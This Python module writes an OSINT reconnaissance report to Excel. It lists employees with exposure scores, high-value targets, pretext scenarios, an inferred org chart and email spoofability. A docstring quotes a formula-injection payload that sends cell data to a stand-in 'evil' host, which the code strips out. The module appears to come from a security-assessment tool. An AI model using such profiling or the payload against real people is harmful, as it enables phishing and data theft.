"""Excel report writer (openpyxl): Summary, Employees, Role Contacts, Documents, Crawl Log."""

from __future__ import annotations

import json
from datetime import datetime
from pathlib import Path

from openpyxl import Workbook
from openpyxl.styles import Alignment, Font, PatternFill
from openpyxl.utils import get_column_letter

from .audit import describe as describe_audit
from .tools.crawler import scope_label
from .orgchart import direct_reports
from .attack import coverage, label as attack_label, map_finding
from .analysis import exposure_score, high_value_targets, target_category


def _photo(e: dict) -> str | None:
    """Photo URL, marked when it came from the person's Gravatar rather than the client's site."""
    url = e.get("photo_url")
    return f"{url} (Gravatar)" if url and e.get("photo_source") == "gravatar" else url


def _target(e: dict) -> str | None:
    if e.get("affiliation", "employee") != "employee":
        return None
    return target_category(e.get("title"), e.get("department"))


def person_exposure(e: dict) -> tuple[int, str, list[str]]:
    """Exposure score for a person, counting direct reports when the org chart found any."""
    return exposure_score(e, len(e.get("direct_reports") or []))

def _harden(wb: Workbook) -> None:
    """Neutralise formula injection and make URLs clickable.

    Every value in this workbook comes from scraped, attacker-controllable web pages. openpyxl
    stores any string starting with '=' as a formula, so a page containing
    '=HYPERLINK("http://evil/?"&A2,"Click")' would execute when the report is opened. The
    tool never writes formulas itself, so every formula cell is forced back to plain text.
    """
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                v = cell.value
                if not isinstance(v, str):
                    continue
                if cell.data_type == "f":
                    cell.data_type = "s"
                elif v.startswith(("http://", "https://")) and not any(ch.isspace() for ch in v) and len(v) < 2000:
                    cell.hyperlink = v
                    cell.font = Font(color="0563C1", underline="single")


HEADER_FILL = PatternFill("solid", fgColor="1F3864")
HEADER_FONT = Font(bold=True, color="FFFFFF")
WRAP = Alignment(wrap_text=True, vertical="top")


def _sheet(wb: Workbook, title: str, headers: list[str], rows: list[list], widths: list[int]):
    ws = wb.create_sheet(title)
    ws.append(headers)
    for cell in ws[1]:
        cell.fill, cell.font = HEADER_FILL, HEADER_FONT
    for r in rows:
        ws.append(["" if v is None else v for v in r])
    for i, w in enumerate(widths, start=1):
        ws.column_dimensions[get_column_letter(i)].width = w
    for row in ws.iter_rows(min_row=2):
        for cell in row:
            cell.alignment = WRAP
    ws.freeze_panes = "A2"
    if rows:
        ws.auto_filter.ref = ws.dimensions
    return ws


def write_report(state: dict, path: Path) -> Path:
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    wb = Workbook()
    wb.remove(wb.active)

    target = state.get("target") or {}
    summary = state.get("summary") or {}
    fmt = state.get("email_format") or {}
    employees = state.get("employees", [])
    docs = state.get("documents", [])

    # --- Summary
    ws = wb.create_sheet("Summary")
    ws.column_dimensions["A"].width = 28
    ws.column_dimensions["B"].width = 110
    ws.append(["OSINT Reconnaissance Report" + (" (REDACTED - contact details masked)"
                                                 if state.get("redacted") else "")])
    ws["A1"].font = Font(bold=True, size=16)
    rows = [
        ("Generated", datetime.now().strftime("%Y-%m-%d %H:%M")),
        ("Input address", state.get("address")),
        ("Input company name", state.get("company_name") or "(not provided)"),
        ("Geocoded location", (state.get("location") or {}).get("display_name")),
        ("Target organization", target.get("name")),
        ("Official website", target.get("website")),
        ("Target confidence", f"{target.get('confidence', '')} - {target.get('reasoning', '')}"),
        ("Scope", scope_label(state.get("crawl_scope") or state.get("scope_domain", ""))),
        ("Pages visited", len(state.get("pages_visited", []))),
        ("Named individuals", len(employees)),
        ("  employees", sum(1 for e in employees if e.get("affiliation", "employee") == "employee")),
        ("  affiliates / external", sum(1 for e in employees if e.get("affiliation", "employee") != "employee")),
        ("  with email", sum(1 for e in employees if e.get("email"))),
        ("  with inferred email", sum(1 for e in employees if e.get("email_inferred"))),
        ("  with phone", sum(1 for e in employees if e.get("phone"))),
        ("  with photo", sum(1 for e in employees if e.get("photo_url"))),
        ("  with social profiles", sum(1 for e in employees if e.get("social_links"))),
        ("  exposure High / Medium / Low", " / ".join(
            str(sum(1 for e in employees if person_exposure(e)[1] == lvl)) for lvl in ("High", "Medium", "Low"))),
        ("  high-value targets", ", ".join(f"{len(v)} {k}" for k, v in high_value_targets(employees).items()) or "none"),
        ("Org social accounts", len(state.get("org_socials", []))),
        ("Role contacts", len(state.get("role_contacts", []))),
        ("Documents analyzed", len(docs)),
        ("RAG index", f"{state.get('index_chunks', 0)} chunks at {state.get('index_path')}" if state.get("index_path") else "not built"),
        ("Email provider", (state.get("email_security") or {}).get("provider", "unknown")),
        ("Email spoofability", ((state.get("email_security") or {}).get("spoofability") or "unknown").upper()),
        ("Subdomains (CT logs)", f"{(state.get('subdomains') or {}).get('count', 0)} hostnames, "
                                 f"{len((state.get('subdomains') or {}).get('interesting', []))} interesting"
                                 if state.get("subdomains") else "not available"),
        ("Email format", summary.get("email_format") or fmt.get("description") or "Not determined"),
        ("", ""),
        ("Executive summary", summary.get("executive_summary", "")),
        ("Findings", ", ".join(f"{n} {sev}" for sev in ("critical", "high", "medium", "low", "info")
                               if (n := sum(1 for f in summary.get("findings", []) if f.get("severity") == sev)))
                     or "none"),
        ("MITRE ATT&CK techniques", "\n".join(f"{t} ({n})" for t, n in coverage(summary.get("findings", [])))
                                    or "none"),
        ("LLM usage", state.get("llm_usage", "")),
        ("Request audit", describe_audit(state["audit_summary"]) if state.get("audit_summary") else "n/a"),
        ("Time per step", ", ".join(f"{t['node']} {t['seconds']:.1f}s" for t in
                                    sorted(state.get("timings") or [], key=lambda t: -t["seconds"])) or "n/a"),
        ("Errors / warnings", "\n".join(state.get("errors", [])[:30])),
    ]
    for k, v in rows:
        ws.append([k, "" if v is None else v])
    for row in ws.iter_rows(min_row=2):
        row[0].font = Font(bold=True)
        for c in row:
            c.alignment = WRAP

    _sheet(wb, "Findings", ["Severity", "Title", "Category", "Evidence", "Recommendation", "Source",
                            "MITRE ATT&CK"],
           [[f.get("severity", "").upper(), f.get("title"), f.get("category"), f.get("evidence"),
             f.get("recommendation"), f.get("source"),
             "\n".join(attack_label(t) for t in (f.get("attack") or map_finding(f)))]
            for f in summary.get("findings", [])],
           [10, 45, 18, 70, 60, 16, 48])
    sev_fill = {"CRITICAL": "7B0000", "HIGH": "C00000", "MEDIUM": "ED7D31", "LOW": "FFC000", "INFO": "A6A6A6"}
    for row in wb["Findings"].iter_rows(min_row=2, max_col=1):
        color = sev_fill.get(row[0].value)
        if color:
            row[0].fill = PatternFill("solid", fgColor=color)
            row[0].font = Font(bold=True, color="FFFFFF")

    scored = [(e, *person_exposure(e)) for e in employees]
    if state.get("pretexts"):
        _sheet(wb, "Pretext Risks", ["Group", "Likelihood", "People (reachable)", "Likely scenario",
                                     "Why it would be credible", "Defenses / training", "MITRE ATT&CK"],
               [[p["group"], p["likelihood"].upper(), f"{p['people']} ({p['reachable']})", p["scenario"],
                 "\n".join(f"• {e}" for e in p["evidence"]), "\n".join(f"• {d}" for d in p["defenses"]),
                 "\n".join(attack_label(t) for t in p["attack"])] for p in state["pretexts"]],
               [22, 11, 14, 50, 60, 60, 40])

    _sheet(wb, "Employees",
           ["Name", "Affiliation", "Exposure", "Exposure score", "Why exposed", "High-value target", "Title",
            "Department", "Email", "Inferred email (unverified)", "Phone", "Location", "Photo URL", "Social links",
            "Source URL"],
           [[e.get("name"), e.get("affiliation", "employee"), level, score, ", ".join(reasons), _target(e),
             e.get("title"), e.get("department"), e.get("email"), e.get("email_inferred"), e.get("phone"),
             e.get("location"), _photo(e), "\n".join(e.get("social_links") or []), e.get("source_url")]
            for e, score, level, reasons in sorted(
                scored, key=lambda x: (x[0].get("affiliation", "employee") != "employee", -x[1], x[0]["name"]))],
           [26, 12, 10, 10, 40, 22, 32, 28, 30, 30, 18, 22, 45, 45, 60])
    level_fill = {"High": "C00000", "Medium": "ED7D31", "Low": "A6A6A6"}
    for row in wb["Employees"].iter_rows(min_row=2, min_col=3, max_col=3):
        if color := level_fill.get(row[0].value):
            row[0].fill = PatternFill("solid", fgColor=color)
            row[0].font = Font(bold=True, color="FFFFFF")

    if state.get("org_chart"):
        _sheet(wb, "Org Chart (inferred)", ["Name", "Title", "Department", "Seniority level", "Reports to (inferred)",
                                            "Why", "Direct reports"],
               [[r["name"], r["title"], r["department"], r["level"], r["manager"], r["reason"],
                 ", ".join(direct_reports(state["org_chart"]).get(r["name"], []))] for r in state["org_chart"]],
               [26, 45, 30, 10, 26, 45, 60])

    _sheet(wb, "Role Contacts", ["Label", "Email", "Phone", "Source URL"],
           [[r.get("label"), r.get("email"), r.get("phone"), r.get("source_url")]
            for r in state.get("role_contacts", [])],
           [32, 32, 18, 60])

    sec = state.get("email_security") or {}
    if sec:
        ws2 = wb.create_sheet("Email Security")
        ws2.column_dimensions["A"].width = 26
        ws2.column_dimensions["B"].width = 110
        for k, v in [
            ("Domain", sec.get("domain")), ("Mail provider", sec.get("provider")),
            ("MX hosts", "\n".join(sec.get("mx", []))),
            ("SPF record", sec["spf"].get("record") or "MISSING"), ("SPF 'all' qualifier", sec["spf"].get("all")),
            ("DMARC record", sec["dmarc"].get("record") or "MISSING"), ("DMARC policy", sec["dmarc"].get("policy")),
            ("DMARC subdomain policy", sec["dmarc"].get("subdomain_policy")), ("DMARC reports to", sec["dmarc"].get("rua")),
            ("Spoofability", (sec.get("spoofability") or "").upper()),
            ("Why", "\n".join(sec.get("reasons", []))),
            ("Authorized third-party senders", "\n".join(sec.get("senders", []))),
        ]:
            ws2.append([k, "" if v is None else v])
        for row in ws2.iter_rows():
            row[0].font = Font(bold=True)
            for c in row:
                c.alignment = WRAP

    _sheet(wb, "Org Social Accounts", ["Network", "URL", "Found on"],
           [[s.get("network"), s.get("url"), s.get("source_url")] for s in state.get("org_socials", [])],
           [16, 60, 60])

    _sheet(wb, "Documents",
           ["Title", "Type", "Sensitivity", "Summary", "Security-relevant items", "File", "Pages read",
            "Author / modified by / company", "Software (metadata)", "Created", "URL"],
           [[d.get("title"), d.get("doc_type"), d.get("sensitivity"), d.get("summary"),
             "\n".join(f"• {i}" for i in d.get("security_relevant_items", [])),
             d.get("file_type"), d.get("pages_read"),
             " / ".join(dict.fromkeys(filter(None, [(d.get("metadata") or {}).get("author"),
                                                     (d.get("metadata") or {}).get("last_modified_by"),
                                                     (d.get("metadata") or {}).get("company")]))) or None,
             " / ".join(dict.fromkeys(filter(None, [(d.get("metadata") or {}).get("creator"),
                                                     (d.get("metadata") or {}).get("producer")]))),
             (d.get("metadata") or {}).get("created"), d.get("url")] for d in docs],
           [30, 18, 12, 50, 70, 8, 10, 22, 28, 16, 60])

    subs = state.get("subdomains") or {}
    if subs.get("hosts"):
        _sheet(wb, "Subdomains", ["Host", "Why interesting", "Public DNS (A records)", "Status"],
               [[h["host"], ", ".join(h["tags"]), ", ".join(h.get("ips") or []),
                 {True: "live", False: "no public record (stale certificate?)", None: "lookup failed"}.get(h.get("live"), "")
                 if "live" in h else ""] for h in subs["hosts"]], [50, 40, 40, 34])

    wb_checked = (state.get("wayback") or {}).get("checked") or []
    if wb_checked:
        _sheet(wb, "Web Archive", ["Live status", "Kind", "URL", "Archived", "Archive copy"],
               [[c["status"], c["kind"], c["url"], f"{c['timestamp'][:4]}-{c['timestamp'][4:6]}-{c['timestamp'][6:8]}",
                 c["archive_url"]] for c in sorted(wb_checked, key=lambda c: c["status"] != "removed")],
               [12, 10, 70, 12, 90])

    ch = state.get("changes") or {}
    if ch:
        rows = [["Person added", n, "", ""] for n in ch.get("people_added", [])]
        rows += [["Person removed", n, "", ""] for n in ch.get("people_removed", [])]
        rows += [["Person changed", f"{c['name']} ({c['field']})", c["old"], c["new"]]
                 for c in ch.get("people_changed", [])]
        rows += [["Document added", u, "", ""] for u in ch.get("documents_added", [])]
        rows += [["Document removed", u, "", ""] for u in ch.get("documents_removed", [])]
        rows += [["Person on newly crawled page", n, "", ""] for n in ch.get("people_newly_covered", [])]
        rows += [["Person not re-checked (page not crawled)", n, "", ""] for n in ch.get("people_not_rechecked", [])]
        rows += [["Email security", c["field"], c["old"], c["new"]] for c in ch.get("email_security_changes", [])]
        ws_ch = _sheet(wb, "Changes", ["Change", "Item", "Before", "After"], rows or [["No changes", "", "", ""]],
                       [18, 60, 35, 35])
        ws_ch.append([])
        ws_ch.append([f"Compared with the run saved at {ch.get('previous_saved_at')}"])

    if state.get("audit"):
        ws_a = _sheet(wb, "Audit Log", ["Time", "Kind", "Service / host", "Request", "Outcome", "Detail"],
                      [[a["time"], a["kind"], a["service"], a["url"], a["outcome"], a["detail"]]
                       for a in state["audit"]], [20, 12, 34, 80, 22, 50])
        ws_a.append([])
        ws_a.append([describe_audit(state.get("audit_summary") or {})] if state.get("audit_summary") else [])

    _sheet(wb, "Crawl Log", ["URL", "Purpose", "Status", "Items found"],
           [[p["url"], p["purpose"], p["status"], p["found"]] for p in state.get("pages_visited", [])],
           [80, 12, 18, 12])

    _harden(wb)
    wb.save(path)
    return path


# ----------------------------------------------------------------------------- run persistence

_SKIP_KEYS = {"corpus"}  # raw page text lives in the RAG index; keep run files small


def save_run(state: dict, path: Path) -> Path:
    """Write the final graph state as JSON (for replay in the UI)."""
    path = Path(path)
    data = {k: v for k, v in state.items() if k not in _SKIP_KEYS}
    data["saved_at"] = datetime.now().isoformat(timespec="seconds")
    path.write_text(json.dumps(data, indent=1, default=str, ensure_ascii=False), encoding="utf-8")
    return path


def list_runs(output_dir: Path) -> list[dict]:
    """Saved runs, newest first: [{path, target, saved_at, people}]."""
    runs = []
    for f in Path(output_dir).glob("osint_*.json"):
        try:
            d = json.loads(f.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError):
            continue
        runs.append({"path": str(f), "target": (d.get("target") or {}).get("name", f.stem),
                     "saved_at": d.get("saved_at", ""), "people": len(d.get("employees", []))})
    return sorted(runs, key=lambda r: r["saved_at"], reverse=True)


def load_run(path: Path) -> dict:
    """A saved run, for replay. Its report is the .xlsx next to the JSON (export writes both with one name).

    The stored report_path is only used if that file exists: a run JSON copied from a teammate's machine
    points into their home folder, and the UI's attempt to rebuild the workbook there crashed the page
    ("Access is denied" for their user folder); a run saved without report_path opened as "did not
    complete". The UI rebuilds a missing workbook next to the JSON from the saved data."""
    path = Path(path)
    data = json.loads(path.read_text(encoding="utf-8"))
    stored = data.get("report_path")
    if not stored or not Path(stored).exists():
        data["report_path"] = str(path.with_suffix(".xlsx"))
    return data
